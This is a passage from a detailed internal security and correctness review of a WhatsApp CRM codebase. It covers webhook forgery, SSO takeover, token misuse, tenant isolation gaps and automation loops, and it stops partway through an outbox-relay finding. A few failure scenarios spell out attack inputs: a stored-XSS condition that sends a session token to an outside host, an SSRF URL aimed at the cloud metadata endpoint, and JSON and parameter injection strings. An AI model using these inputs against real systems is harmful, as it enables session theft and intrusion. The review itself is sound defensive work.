# WA CRM — Full Code Review

**Date:** 2026-12-01
**Commit reviewed:** `e977054` (main, clean working tree)
**Scope:** the whole repository: Go backend (`cmd/`, `internal/`, `pkg/`, about 85k lines) and Vue frontend (`frontend/src`, about 69k lines).

> This file is outside `docs/src/content`, so the Starlight docs site does not publish it.

---

## How to read this document

The review was split into four areas, each reviewed in parallel:

1. Backend security and correctness: the HTTP layer, auth, permissions and tenant isolation.
2. The engines that run without someone clicking: automation, chatbot, calling, campaigns and the event outbox.
3. Backend duplication and integration: parallel code paths in the domain layer.
4. Frontend bugs, duplication, and i18n/RTL.

Every finding has:

- **ID**: `SEC` security, `COR` backend correctness, `DUP` backend duplication or integration, `FE` frontend bug, `FED` frontend duplication, `I18N` translations and RTL.
- **Severity**: Critical, High, Medium or Low.
- **Status**:
  - **✔ Verified**: the lines were re-read during the final pass to confirm the defect.
  - **Confirmed**: a reviewer traced the code path by reading it.
  - **Suspected**: the code is confirmed, but the runtime effect is inferred and should be checked at runtime.
- **Where**: `file:line` (paths relative to the repo root unless shown otherwise).
- **Problem**, **Failure scenario** and **Fix**.

Where two reviews found the same problem, it is merged into one entry, and "Also found as" names the other reviewer's angle. Nothing has been dropped.

### Checks that were run

| Check | Result |
|---|---|
| `go vet ./...` | Clean (exit 0) |
| `go test ./cmd/wacrm/ -run Permission` (the route-permission table test) | Pass |
| `npx vue-tsc --noEmit` (frontend type check) | Clean (exit 0) |
| `v-html` / `innerHTML` search in `frontend/src` | None found, so there is no XSS sink of that kind |
| Shared top bar (commit `c364fa0`) | Complete: every routed view except the inbox and the auth pages uses `PageHeader` or `DetailPageLayout` |

None of the defects below are caught by the compiler, `vet` or the type checker.

### Counts

| Area | Critical | High | Medium | Low | Total |
|---|---|---|---|---|---|
| Security (SEC) | 2 | 11 | 11 | 10 | 34 |
| Backend correctness (COR) | 1 | 8 | 18 | 11 | 38 |
| Backend duplication (DUP) | — | 3 | 14 | 3 | 20 |

Entries rated "Low/Medium" are counted as Low.
| Frontend bugs (FE) | — | 3 | 9 | 4 | 16 |
| Frontend duplication (FED) | — | 1 | 7 | 2 | 10 |
| i18n / RTL (I18N) | — | 1 | 3 | — | 4 |

---

# Part 1: Security

## SEC-01: Anyone on the internet can forge Meta webhooks
**Severity:** Critical · **Status:** ✔ Verified
**Where:** `internal/handlers/webhook.go:177-196`; template-status handling at `webhook.go:504-560`; per-message goroutine at `webhook.go:331`; unused global secret at `internal/config/config.go:148`.

**Problem.** The `X-Hub-Signature-256` check has five holes:
1. It only runs `if len(signature) > 0`. A request with no header skips verification entirely.
2. Accounts whose `AppSecret == ""` are skipped (`continue`).
3. After the first verified change the loop `break`s, so later changes in the same entry are never checked.
4. Changes with no `phone_number_id`, such as `message_template_status_update`, are never checked.
5. The global `whatsapp.app_secret` from config is never used as a fallback.

On top of that, every inbound message starts its own goroutine with no cap.

**Failure scenario.** An attacker who knows or guesses a `phone_number_id` sends `POST /api/webhook` with no signature header. The server processes it fully:
- Fake inbound messages drive the chatbot, automations and transfers.
- Fake marketing opt-outs.
- A contact-sync "remove".
- Fake call events.
- A forged `message_template_status_update` for a WABA id changes template status and pauses campaigns.

Because each message spawns an uncapped goroutine, the same request also works as a cheap denial-of-service.

**Fix.**
- Always require a valid signature. Reject any request with a missing or invalid header.
- Verify the signature over the raw body once, against the app secret: the account's secret, or the global `whatsapp.app_secret` when the account has none.
- Refuse to process accounts with no secret available, and say so in the account settings.
- Process messages through a bounded worker pool instead of one goroutine per message.

---

## SEC-02: An admin of one org can take over any account (super admins included) through SSO
**Severity:** Critical · **Status:** ✔ Verified
**Where:** `internal/handlers/sso.go:282-284` (user lookup), `sso.go:149` (provider config selection), `sso.go:619-621` (Microsoft email claim).

**Problem.**
- The SSO callback looks up the user with `WHERE email = ?` across all orgs. It never checks that the user belongs to the org whose SSO configuration ran.
- The start of the flow picks the first enabled config of that provider type from any org.
- For Microsoft the email comes from `mail` / `userPrincipalName`, which are not verified emails.
- No provider's `email_verified` claim is checked.

**Failure scenario.** An org-A admin saves a "custom" SSO provider whose user-info endpoint returns `{"email":"superadmin@x"}`. Logging in through it signs the attacker in as the super admin.

**Fix.**
- Make the SSO flow carry the org ID end to end, by putting it in the state and selecting the config by org.
- Only match users who are members of that org.
- Require `email_verified == true` where the provider supplies it, and do not trust `userPrincipalName` as an email.
- Never let SSO log in a super admin unless that is explicitly allowed.

---

## SEC-03: An access token can be refreshed forever, and token types are interchangeable
**Severity:** High · **Status:** ✔ Verified
**Where:** `internal/handlers/auth.go:295-303` (refresh), `auth.go:354-366` (access token issue), `auth.go:565-574` (WS token issue), `internal/middleware/middleware.go:176` (`AuthWithDB`).

**Problem.**
- The single-use check in Redis runs only `if claims.ID != ""`. Access tokens and WS tokens are issued without a JTI, so the check is skipped for them.
- In the other direction, `AuthWithDB` checks no token type, `sub` or `iss`, so refresh tokens and WS tokens are accepted as Bearer access tokens.
- The WS token's "single use" is never enforced anywhere.

**Failure scenario.** `POST /api/auth/refresh` with body `{"refresh_token":"<any access or WS token>"}` and no cookies returns a fresh access and refresh pair. A stolen 15-minute access token, or a 30-second WS token, becomes a permanent session that logout cannot revoke.

**Fix.**
- Add a `typ` claim (`access` / `refresh` / `ws`) to every token.
- Refresh accepts only `typ=refresh` and always requires a JTI that exists in Redis.
- The auth middleware accepts only `typ=access`. The WS upgrade accepts only `typ=ws` and deletes its JTI on use.

---

## SEC-04: Deactivated users stay signed in indefinitely
**Severity:** High · **Status:** Confirmed
**Where:** `internal/middleware/middleware.go:139-202`, `internal/handlers/cache.go:460-527` (`getUserPermissionsCached`), `internal/handlers/auth.go:417-499` (`SwitchOrg`), `internal/entityrefs/entityrefs.go:242`.

**Problem.**
- Neither the middleware nor the permission cache checks `users.is_active`.
- `SwitchOrg` issues new tokens without checking `IsActive`.
- Deactivation doesn't touch memberships or refresh-token JTIs.

**Failure scenario.** A deactivated user calls `/api/auth/switch-org` with their home org every 14 minutes and keeps full access forever.

**Fix.**
- Check `is_active` in the auth middleware: cache it with the permissions and invalidate it on change.
- Check it in `SwitchOrg` and refresh.
- On deactivation, delete all of the user's refresh JTIs from Redis.

---

## SEC-05: SSRF and memory exhaustion in template send (`header_media_url`)
**Severity:** High · **Status:** Confirmed
**Also found as:** a duplication finding, where the template API's fetch bypasses `safehttp` and the plan's X12 fix missed this site.
**Where:** `internal/handlers/messages.go:934` (fetch), `messages.go:972` (saved locally for the chat preview).

**Problem.** `http.Get(req.HeaderMediaURL)` uses Go's default client: no `safehttp`, no timeout, and `io.ReadAll` with no size limit. The body is uploaded to WhatsApp and also saved locally for the preview.

**Failure scenario.**
- Anyone with `chat:write` sends `header_media_url=http://169.254.169.254/...` (cloud metadata) and reads the response back from the stored message media.
- A huge or slow URL exhausts memory or ties up the request.

**Fix.** Use the `safehttp` client with a timeout, an `io.LimitReader` cap matching WhatsApp's media size limits, and a content-type allowlist.

---

## SEC-06: One panic in any handler crashes the whole server
**Severity:** High · **Status:** ✔ Verified
**Where:** `internal/middleware/middleware.go:120-131` (`Recovery`), registered at `cmd/wacrm/main.go:267` with `g.Before(...)`. An example panic path is `internal/handlers/sso.go:551` → `:179`.

**Problem.** `Recovery` is a *Before* hook. Its deferred `recover()` runs when the hook function returns, which is before the handler is even called, so it protects nothing. No `Router.PanicHandler` is set, and fasthttp does not recover panics on its own.

**Failure scenario.** A nil dereference in any handler, for example in the SSO init path when the OAuth config fails to decrypt (`sso.go:551` then `:179`), kills the process for every tenant.

**Fix.** Set `router.PanicHandler` on the fastglue/fasthttp router (or wrap the top-level handler in a function that defers `recover()` around the call), log the panic and return 500. Delete the no-op Before hook.

---

## SEC-07: Anyone who knows an org's UUID can join it
**Severity:** High · **Status:** Confirmed
**Where:** `internal/handlers/auth.go:110-264` (`Register`), `internal/handlers/organization.go:438-443` (`ListOrganizations`), `internal/models/roles.go:410` (system manager role has `organizations:read`).

**Problem.**
- `Register` adds the caller to any `organization_id` with that org's default role (usually agent).
- There is no invite token and no setting to turn this off. The frontend uses `/register?org=<uuid>` as a permanent link that can't be rotated.
- `ListOrganizations` returns every tenant's ID to anyone with `organizations:read`, which the system manager role has.

**Failure scenario.** A manager in org A lists all orgs, registers into org B, and reads B's chats.

**Fix.**
- Replace the org-ID registration link with invite tokens that expire, can be revoked and are optionally tied to an email.
- Add a per-org "allow self-registration" setting, off by default.
- Limit `ListOrganizations` to the caller's own memberships unless they are a super admin.

---

## SEC-08: Removing an org member does not remove their access
**Severity:** High · **Status:** Confirmed
**Also relates to:** plan item S8 (user release), which is only half done.
**Where:** `internal/handlers/organization.go:749-781` (`RemoveOrganizationMember`), `internal/handlers/cache.go:476-478` (permission fallback).

**Problem.**
- `RemoveOrganizationMember` only soft-deletes the membership row.
- Permission lookup falls back to `users.role_id` when the org is the user's home org, so a removed home-org member keeps their role.
- It never calls `releaseUserWork`, so their conversations and transfers stay assigned, and their API keys stay active.

**Failure scenario.** An admin removes a departing employee from the org. The employee keeps logging in with full permissions, their assigned conversations stay stuck under their name, and their API keys keep working.

**Fix.**
- On removal: delete the user's refresh JTIs for that org, invalidate the permission cache, revoke that user's API keys in the org, and call `releaseUserWork`.
- Remove the `users.role_id` fallback for orgs where the user no longer has a membership row.

---

## SEC-09: An API key is not bound to its org
**Severity:** High · **Status:** Confirmed
**Where:** `internal/handlers/app.go:78-100` (`getOrgID`).

**Problem.** `getOrgID` honours the `X-Organization-ID` header for API-key requests too.

**Failure scenario.** A key created in org A, sent with `X-Organization-ID: B`, acts in every org the key's creator belongs to. A super admin's key reaches every tenant.

**Fix.** For API-key authentication, always use the key's own `organization_id` and ignore (or reject) a mismatched `X-Organization-ID`.

---

## SEC-10: An org admin can take over a super admin's account
**Severity:** High · **Status:** Confirmed
**Where:** `internal/handlers/users.go:503-524` (`UpdateUser`).

**Problem.** Anyone with `users:write` can change the email and password of any native user whose home org is theirs. Only the `is_super_admin` flag itself is protected.

**Failure scenario.** An org admin changes the super admin's email and password, then logs in as them.

**Fix.**
- Super-admin accounts can only be edited by a super admin.
- Changing another user's password should go through a reset flow, not a direct set.
- Changing a user's email should require verification.

---

## SEC-11: `AssignAgentTransfer` checks no permission
**Severity:** High · **Status:** Confirmed
**Where:** `internal/handlers/agent_transfers.go:695-790` (assign at `:747`); the route table claims `transfers:write` at `cmd/wacrm/route_permissions.go:179`.

**Problem.** The handler only calls `getOrgAndUserID`. It never checks the permission the route table says it needs, and it skips the queue-pickup and team checks that `PickNextTransfer` performs.

**Failure scenario.**
- With body `{}`, a user without write access takes any active transfer from any team or agent.
- With `{"agent_id":""}`, they unassign it.

**Fix.**
- Enforce `transfers:write` in the handler.
- Reuse the team-membership and queue rules from `PickNextTransfer`.
- Move the logic into `transfers.Service` with its per-contact lock (see DUP-12).
- Add a test asserting that every route's declared permission is actually checked.

---

## SEC-12: Users can make themselves admin
**Severity:** Medium · **Status:** Confirmed
**Where:**
- `internal/handlers/roles.go:305-317` (`UpdateRole`) and `roles.go:177` (`CreateRole`)
- `internal/handlers/users.go:528-541` (`UpdateUser` role change)
- `internal/handlers/organization.go:811-825` (`UpdateOrganizationMemberRole`)
- `users.go:431, 517-524` (password and email change)

**Problem.**
- A holder of `roles:write` can add every permission to their own role.
- A holder of `users:write` can set their own role to admin.
- `UpdateOrganizationMemberRole` has no self check and no last-admin guard.
- `UpdateUser` lets a user change their own password and email without the current password, which bypasses `ChangePassword`.

**Failure scenario.** A manager with `roles:write` edits their own role to include every permission and becomes a de facto admin.

**Fix.**
- A user may not edit their own role, change their own role assignment, or grant permissions they don't already hold.
- Add a last-admin guard to every path that changes a role.
- Route self password and email changes through `ChangePassword`, which requires the current password.

---

## SEC-13: Revoking super admin takes up to 6 hours to apply
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/users.go:556-587`, `internal/handlers/cache.go:25` (6h TTL), `cache.go:541` (`IsSuperAdmin` passes every check).

**Problem.** The permission cache is cleared only when the user's *role* changes. The cached `IsSuperAdmin` flag lives for 6 hours, and it short-circuits every permission check.

**Failure scenario.** A compromised super admin is demoted, but keeps full cross-tenant access for up to 6 hours.

**Fix.** Invalidate the user's permission cache on any change to `is_super_admin`, `is_active`, membership or role. Consider a much shorter TTL for the super-admin flag.

---

## SEC-14: Call controls have no org check (cross-tenant)
**Severity:** Medium · **Status:** Confirmed
**Also found as:** the call-permission request contact lookup has no scope (duplication review, send paths).
**Where:**
- `internal/handlers/call_transfers.go:213-250` (`HoldCall`, `ResumeCall`)
- `internal/handlers/outgoing_calls.go:75-101` (`HangupOutgoingCall`), with an id-only update at `outgoing_calls.go:96-98`
- `outgoing_calls.go:133` and `:149` (call-permission request)

**Problem.**
- The call-log ID from the URL is passed straight to the CallManager, which never compares orgs. The follow-up DB update filters by ID only.
- The call-permission request looks up the contact with no agent scope and sends with a direct client call (no message row).

**Failure scenario.**
- Anyone with `call_transfers:write` or `outgoing_calls:write` holds or hangs up another org's live call by ID.
- Any agent can send a call-permission request to any contact ID.

**Fix.**
- Load the call log scoped by `organization_id` before acting, and make the CallManager check that the session's org matches.
- Scope the contact lookup for call-permission requests.
- Send the request through the messaging service (DUP-01).

---

## SEC-15: Several endpoints skip the agent contact scope that sibling endpoints enforce
**Severity:** Medium · **Status:** Confirmed
**Where:**

| Endpoint / helper | Location | What's missing | Sibling that does it right |
|---|---|---|---|
| `contactForAction` (resolve, snooze, pending, assign) | `internal/handlers/inbox.go:278` | org check only | bulk path `conversations.go:171`, reopen |
| `GetConversation` | `inbox.go:~477` | not scoped | — |
| `UpdateContact`, `UpdateContactTags`, `AssignContact`, `DeleteContact` | `contacts.go:1235-1790` | org only | bulk update `contacts_bulk.go:73` |
| `GetMessages` | `contacts.go:329` | **no permission check at all** despite the declared `contacts:read` | — |
| `ServeMedia` | `media.go:146` | **no permission check at all** | — |
| Contacts export | `import_export.go:300-347` | scoped only when `segment_id` is set | — |

**Problem.** "Agents only see their own contacts" is enforced in some handlers and not in others.

**Failure scenario.** This matters for custom restricted roles. The built-in agent role holds `contacts:read`, so the scope never applies to it. A restricted-role user resolves, snoozes or reads messages of a contact they can't see in the list, or exports every contact by leaving out `segment_id`.

**Fix.** Use one visibility predicate (DUP-08) in every contact and conversation handler. Add permission checks to `GetMessages` and `ServeMedia`. Add a test that runs every contact-touching route as a restricted user.

---

## SEC-16: Assignee and team IDs are not validated against the org
**Severity:** Medium · **Status:** Confirmed
**Where:** bulk assign `internal/handlers/conversations.go:186`; team ID in `AssignConversation` `inbox.go:403-410`, written unchecked at `internal/conversation/service.go:435`; single assigns check `users.organization_id` at `contacts.go:1265` and `inbox.go:394`.

**Problem.**
- Bulk-assign user IDs and the team ID are written without checking they belong to the org.
- Single assigns check `users.organization_id` (home org) instead of `user_organizations` (membership).

**Failure scenario.**
- A conversation assigned to a foreign or deleted user or team disappears from every queue.
- Members whose home org is a different org can't be assigned, while removed home-org users still can.

**Fix.** Validate assignee and team IDs against `user_organizations` and `teams.organization_id`, in one helper used by every assign path, ideally inside `conversation.Service`.

---

## SEC-17: `UpdateCampaign` accepts another org's template and account
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/handlers/campaigns.go:306-324`.

**Problem.** `template_id` and `whats_app_account` aren't org-checked on update (`CreateCampaign` does check them). The reload and preload after the update are also unscoped.

**Failure scenario.** Another org's template name leaks into `GetCampaign`. Start re-checks the template, so the send fails rather than going out, but the data leak is real.

**Fix.** Apply the same org checks as `CreateCampaign`, and scope the reload and preload by `organization_id`.

---

## SEC-18: One tenant could hijack another tenant's inbound traffic
**Severity:** Medium · **Status:** Suspected
**Where:** unique index `(organization_id, phone_id)` at `internal/database/postgres.go:300`; `CreateAccount` in `internal/handlers/accounts.go`; inbound routing by `phone_id` alone at `internal/handlers/cache.go:235`.

**Problem.** The same `phone_id` can be registered in two orgs. `CreateAccount` doesn't check `phone_id` across orgs, and inbound routing picks an account by `phone_id` alone.

**Failure scenario.** Org B registers org A's `phone_id` with an empty app secret. Combined with SEC-01, A's inbound messages could be routed to B.

**Fix.** Make `phone_id` globally unique, using a unique index on `phone_id` alone, and reject duplicates on create. Verify ownership with Meta (Embedded Signup) before activating an account.

---

## SEC-19: The login rate limit can be bypassed, or can lock clients out permanently
**Severity:** Medium · **Status:** Confirmed
**Where:** `internal/middleware/ratelimit.go:60-71, 95-106`.

**Problem.**
- With `trust_proxy=true`, the left-most `X-Forwarded-For` value is trusted, and the client controls it.
- `INCR` and `EXPIRE` are separate calls. If `EXPIRE` fails, the key never expires.

**Failure scenario.**
- An attacker rotates `X-Forwarded-For` to bypass the login, register and SSO limits, which enables password guessing.
- A Redis blip during `EXPIRE` leaves an IP or user stuck at 429 forever.

**Fix.**
- Take the right-most untrusted hop, using a configured trusted-proxy count or CIDR list.
- Do `INCR` + `EXPIRE` atomically, with a Lua script or `SET key 0 EX ttl NX` followed by `INCR`.

---

## SEC-20: User-written JavaScript (custom actions) runs with no timeout or memory cap
**Severity:** High · **Status:** ✔ Verified
**Also found as:** the automation review (goja sandbox) and the security review.
**Where:** `internal/handlers/custom_actions.go:553-574` (`goja.New()` + `RunString`); webhook action body read at `custom_actions.go:474`.

**Problem.**
- There is no `vm.Interrupt` or timer, and no limit on stack or memory.
- The webhook custom action also reads the response body with no size limit.

**Failure scenario.**
- Any org user who can write a custom action puts `while(true){}` in it. Every click pins a CPU core and a goroutine forever, on a server shared by all tenants: a cross-tenant denial of service.
- A webhook action pointed at a huge response exhausts memory.

**Fix.**
- Use `time.AfterFunc(timeout, func(){ vm.Interrupt("timeout") })` and `vm.SetMaxCallStackSize`.
- Run scripts in a bounded worker pool.
- Wrap response bodies in `io.LimitReader`.

---

## SEC-21: Flow preview runs stored condition expressions as JavaScript (stored XSS)
**Severity:** High · **Status:** ✔ Verified
**Also found as:** DUP-15 (three condition evaluators).
**Where:** `frontend/src/composables/useFlowGraphSimulation.ts:655-669` (`new Function` at `:665`).

**Problem.** A flow's condition expression is stored data. The preview rewrites it with regexes into JavaScript and runs it with `new Function` in the browser of whoever opens the preview.

**Failure scenario.** A user who can edit a flow sets a condition to `fetch('//x?'+localStorage.getItem('token'))||true`. When an admin previews the flow, the admin's session data is sent to the attacker. This is stored XSS between members of the same org.

**Fix.** Never evaluate author text as JS. Either evaluate preview conditions through a backend endpoint using the same expr-lang engine, or use a sandboxed parser compatible with expr-lang. See DUP-15.

---

## SEC-22: Customer text and template values go into outgoing HTTP calls without escaping
**Severity:** Medium (High for orgs using API-call nodes) · **Status:** Suspected (the code path is confirmed; real impact depends on the target API)
**Also found as:** DUP-07 (six HTTP-call implementations).
**Where:**
- `internal/handlers/chatbot_processor.go:952` sets `sessionData["user_message"]`.
- `executeConfiguredAPI` at `chatbot_processor.go:772-805` runs `templating.Process` with no URL or JSON encoding. It is used by the api_call, webhook and AI-context nodes.
- The `crmactions` `call_webhook` action interpolates URL, body and headers raw: `internal/crmactions/reach_actions.go:56-85`.

**Problem.** Answers the customer typed and other session data are pasted into URLs, JSON bodies and headers as-is. The plan's X9 escaping fix covered custom actions and IVR, but not automation, chatbot CRM nodes or chatbot API nodes.

**Failure scenario.** A customer types `x&role=admin` or `","admin":true,"x":"` in reply to a prompt, injecting parameters or JSON fields into the org's own backend call. The SSRF-safe client limits *where* the call can go, not *what* it says.

**Fix.** Give `templating` render modes (`EscapeJSON`, `EscapeQuery`, `EscapeHeader`), and make every HTTP-call builder render URL, body and headers in the right mode (see DUP-07).

---

## SEC-23: The Gemini API key leaks into logs
**Severity:** Medium · **Status:** Confirmed
**Where:** key placed in the URL query at `internal/handlers/chatbot_processor.go:1189-1190`; logged at `chatbot_processor.go:397` and at about `chatbot_graph_runner.go:752`.

**Problem.** Go's `*url.Error` includes the full URL, so any request failure logs `request failed: Post "...?key=SECRET"`.

**Failure scenario.** A network error writes the org's Gemini key into the server logs, which are often shipped to third-party log stores.

**Fix.** Send the key in the `x-goog-api-key` header instead of the query string. Redact URLs in error logs.

---

## SEC-24: The `safehttp` blocklist misses some internal ranges
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/safehttp/safehttp.go:35-38`.

**Problem.** These ranges are not blocked:
- `100.64.0.0/10` (CGNAT, including Alibaba Cloud's metadata service at `100.100.100.200`)
- NAT64 `64:ff9b::/96`
- `0.0.0.0/8` beyond `0.0.0.0` itself

**Failure scenario.** On Alibaba Cloud, or networks using CGNAT or NAT64, a webhook or API-call URL reaches internal services.

**Fix.** Add these ranges. Consider checking `netip.Addr.IsGlobalUnicast()` together with an explicit deny list.

---

## SEC-25: SSO login CSRF, and the token exchange uses the default HTTP client
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/sso.go:207-245`.

**Problem.**
- The SSO `state` isn't bound to the browser (no cookie match), so a login CSRF is possible: the victim gets logged in as the attacker.
- The token exchange uses the default HTTP client, with no timeout and no `safehttp` for custom providers.

**Fix.**
- Store the state (and a nonce or PKCE verifier) in a short-lived HttpOnly cookie and compare it on callback.
- Use `safehttp` with timeouts for every provider call.

---

## SEC-26: `ServeIVRAudio` serves from a shared directory with no org check
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/ivr_flows.go:566-610`.

**Problem / Scenario.** Any authenticated user can fetch another org's IVR audio files by name.

**Fix.** Store IVR audio under a per-org path, and check the requested file belongs to the caller's org.

---

## SEC-27: `crypto.Encrypt` silently stores plaintext when the key is empty
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/crypto/crypto.go:16`.

**Problem / Scenario.** With `encryption_key = ""`, the default in `config.example.toml`, app secrets, SSO client secrets and AI keys are stored in plaintext, with no warning.

**Fix.** Refuse to start in production without a key, and log a loud warning in development. Provide a migration that encrypts existing plaintext values once a key is set.

---

## SEC-28: Real-time broadcasts send contact data to the whole org
**Severity:** Medium · **Status:** Confirmed
**Also relates to:** plan item S9 (masking and visibility), which is not done.
**Where:**
- SLA escalation broadcast: `internal/handlers/sla_processor.go:369`
- Transfer broadcast payload with contact name, phone and notes: `internal/handlers/agent_transfers.go:1075-1106`
- Reaction broadcast: `broadcastReactionUpdate` in `internal/handlers/contacts.go`
- About 18 direct `BroadcastToOrg` call sites in total (see DUP-13)

**Problem.** These broadcasts skip the per-contact audience filter (`FilterUsersWhoCanSeeContact`) and phone masking.

**Failure scenario.** An agent who must not see a contact still receives its name, phone number and transfer notes over the WebSocket.

**Fix.** Send only IDs over the socket. The relay already does this for typed events (`crm_events.go:395`). Clients then fetch details through scoped endpoints, or each broadcast filters its audience through the single visibility function (DUP-08).

---

## SEC-29: `DeleteRole` can delete a role that members still hold
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/roles.go:377`.

**Problem / Scenario.** The "in use" check counts only `users.role_id`, not membership roles in `user_organizations`. Deleting such a role leaves members with a dangling role ID, so they have no permissions or hit errors.

**Fix.** Count both, or block deletion through a foreign key with `ON DELETE RESTRICT`.

---

## SEC-30: `DeleteUser` can remove the last admin of another org
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/users.go:657-684`.

**Problem.** The user's memberships in *every* org are removed, but the last-admin check covers only the current org. The check is also count-then-delete with no transaction, so it races.

**Failure scenario.** Deleting a user who is the only admin of another org leaves that org with no admin.

**Fix.** Run the last-admin check for every org the user belongs to, inside one transaction with a row lock.

---

## SEC-31: `CreateAccount` unsets the default account before the insert, with no transaction
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/accounts.go:141-155`.

**Problem / Scenario.** If the insert fails, the org is left with no default WhatsApp account.

**Fix.** Wrap the unset and the insert in one transaction.

---

## SEC-32: The route permission table is wrong for embedded signup
**Severity:** Low · **Status:** Confirmed
**Where:** `cmd/wacrm/route_permissions.go:238` declares `GET /api/embedded-signup/config` as `public()`, but the auth middleware (`cmd/wacrm/main.go:579-596`) still requires login.

**Problem.** It's harmless today, but the table no longer describes reality, so it can't be trusted as the source of truth.

**Fix.** Make the middleware's public-path list come from the route table, so the two can't drift.

---

## SEC-33: Uncapped goroutines per event and per webhook
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/webhook.go:331` (per inbound message), `internal/handlers/crm_events.go:85-108` (per event's webhook dispatch).

**Problem / Scenario.** A burst of inbound traffic, or an event storm such as the automation loop in COR-01, creates unbounded goroutines and memory growth.

**Fix.** Use bounded worker pools with back-pressure.

---

## SEC-34: The audit log is written fire-and-forget
**Severity:** Low · **Status:** Confirmed
**Where:** `internal/handlers/audit.go:147`.

**Problem / Scenario.** Audit entries are written in a goroutine after the change. If the process dies or the write fails, the audit record is lost while the change stands.

**Fix.** Write audit rows in the same transaction as the change, or through the outbox.

---

# Part 2: Backend correctness

## COR-01: Loop protection is bypassed by most actions (automations can loop forever)
**Severity:** Critical · **Status:** ✔ Verified
**Where:**
- Only the contact actions copy `rc.Origin` onto the events they emit: `internal/crmactions/contact_actions.go:68,125,242,324`.
- Services that publish without an Origin:
  - `internal/tasks/service.go:382` (create_task)
  - `internal/deals/service.go:538` (create_deal, move_deal_stage)
  - `internal/conversation/service.go:509` (set_conversation_status, assign_conversation)
- `crmevents.Event.FromAutomation` (`internal/crmevents/event.go:126`) exists but is never called.
- The guard itself: `internal/automation/engine.go:162-167`.

**Problem.** Events produced by those actions arrive with `RuleID=nil, Depth=0`. The self-trigger and depth-3 checks never fire.

**Failure scenario.**
- A rule "task.created → create_task" (no task-type filter) creates tasks without end.
- "conversation.assigned → assign to team" re-assigns forever, sending messages each time if it has a send step.
- Two deal rules that move a deal between two stages ping-pong forever.

All of these continue until someone disables the rule.

**Fix.**
- Pass the run context's Origin into every service method that publishes, for example through a `crmevents.Origin` value on `context.Context` or an explicit parameter, and have `publish` call `FromAutomation`.
- Add a test that runs every action type inside a rule and asserts the emitted event's Origin.

---

## COR-02: The 24-hour reply-window check looks at the wrong date
**Severity:** High · **Status:** ✔ Verified
**Where:**
- `internal/messaging/rules.go:79-83` (`WithinServiceWindow` uses `contact.LastMessageAt`).
- Outbound paths that bump `last_message_at`:
  - `internal/handlers/messages.go:274,650-652`
  - `internal/worker/worker.go:389`
  - the echo handler in `webhook.go` (around line 750)
- Only inbound sets `last_inbound_at` (`chatbot_processor.go:1674`). The model comment at `internal/models/models.go:357` says this is the column the 24-hour window should use.

**Problem.** WhatsApp's free-form window opens only when the *customer* writes. The check reads a column that every *outgoing* send also updates.

**Failure scenario.** After any campaign, bot or agent send, an automation `send_message` passes the window check for 24 hours even if the customer never wrote. Meta rejects the send with an opaque error, and the rule's run history shows a failure nobody understands.

**Fix.** Use `last_inbound_at` (or `conversations.last_customer_message_at`) in `WithinServiceWindow`. Add a unit test: an outbound send must not open the window.

---

## COR-03: Campaign recipients can be sent the same message twice
**Severity:** High · **Status:** Confirmed
**Also found as:** the automation/campaign review (worker side) and the security review (handler side).
**Where:**
- `StartCampaign`: `internal/handlers/campaigns.go:418-485` (status checked at `:421`, updated with no guard, then all pending recipients enqueued)
- `RetryFailed`: `campaigns.go:597-652` (same pattern)
- The scheduler's start does use a guard: `internal/handlers/jobs.go:449-461` (`:454`)
- The worker never re-reads recipient status: `internal/worker/worker.go:71-189`
- Pending reclaim at startup: `internal/queue/redis.go:145`

**Problem.** There are three ways to double-send, plus one smaller issue:
1. **Double start.** Start checks the status, then updates without `WHERE status = <expected>`. A double-click, or a manual Start racing the scheduler tick, enqueues every recipient twice.
2. **Pause then resume.** Pause leaves already-queued jobs in the stream. Resume re-enqueues all pending recipients, so if the backlog hasn't drained, both the old and new job send.
3. **Crash after send.** A worker that crashes after the Meta call but before `XACK` has the job reclaimed at startup and sends again.
4. Pending messages are reclaimed only when a consumer starts. Messages a running worker failed to ack stay in the pending list until a restart (Low).

**Failure scenario.** Every customer in the campaign gets the template twice, and Meta bills twice.

**Fix.**
- Use a conditional update: `UPDATE campaigns SET status='processing' WHERE id=? AND status IN (...)`, and enqueue only if one row was affected. Do the same for `RetryFailed`.
- In the worker, claim each recipient atomically before sending: `UPDATE campaign_recipients SET status='sending' WHERE id=? AND status='pending'`. Skip the job if no row was affected.
- Record the Meta message ID right after the send, so a reclaimed job can see it was already sent.
- Run reclaim periodically, not only at startup.

---

## COR-04: Two quick inbound messages run the chatbot twice on the same session
**Severity:** High · **Status:** Confirmed
**Where:** a goroutine per message at `internal/handlers/webhook.go:331`; duplicate detection is check-then-act at `webhook.go:357-363`; `getOrCreateSession` is check-then-act at `internal/handlers/chatbot_processor.go:685-716`.

**Problem.** There is no lock per contact or session, and both the duplicate check and session creation race.

**Failure scenario.** A customer taps two buttons quickly, or Meta redelivers a webhook. Two `runChatGraph` runs advance the same session, both branches send messages and make API calls, and whichever writes last wins. Two sessions can also be created for one contact.

**Fix.**
- Handle messages for one contact one at a time: a Postgres advisory lock or Redis lock keyed on the contact, or a queue partitioned by contact.
- Make message de-duplication a unique index on the WhatsApp message ID with `ON CONFLICT DO NOTHING`.
- Create sessions with an upsert against a unique index on one active session per contact.

---

## COR-05: The outbox relay loses events when a sink fails, and duplicates side effects when the commit fails
**Severity:** High · **Status:** Confirmed
**Where:** `internal/crmevents/relay.go:124-141` (polling at `relay.go:111`); `internal/crmevents/sinks.go:178-182` (comment) versus the wiring at `internal/handlers/crm_events.go:272`.

**Problem.**
- **Lost events.** A row is marked published even when one of its sinks failed. Only `last_error` records the failure. There is no retry or poison handling for each sink separately.
- **Side effects before commit.** Stream `XAdd`, the WebSocket publish, webhook dispatch and the activity row all happen *before* the relay's transaction commits.
- **Activity rows outside the transaction.** `ActivitySink` writes with `s.DB` (wired as `a.DB`), not the claiming transaction, despite its own comment saying otherwise.

**Failure scenario.**
- A Redis blip during `StreamSink.XAdd` permanently loses the automation trigger for that event.
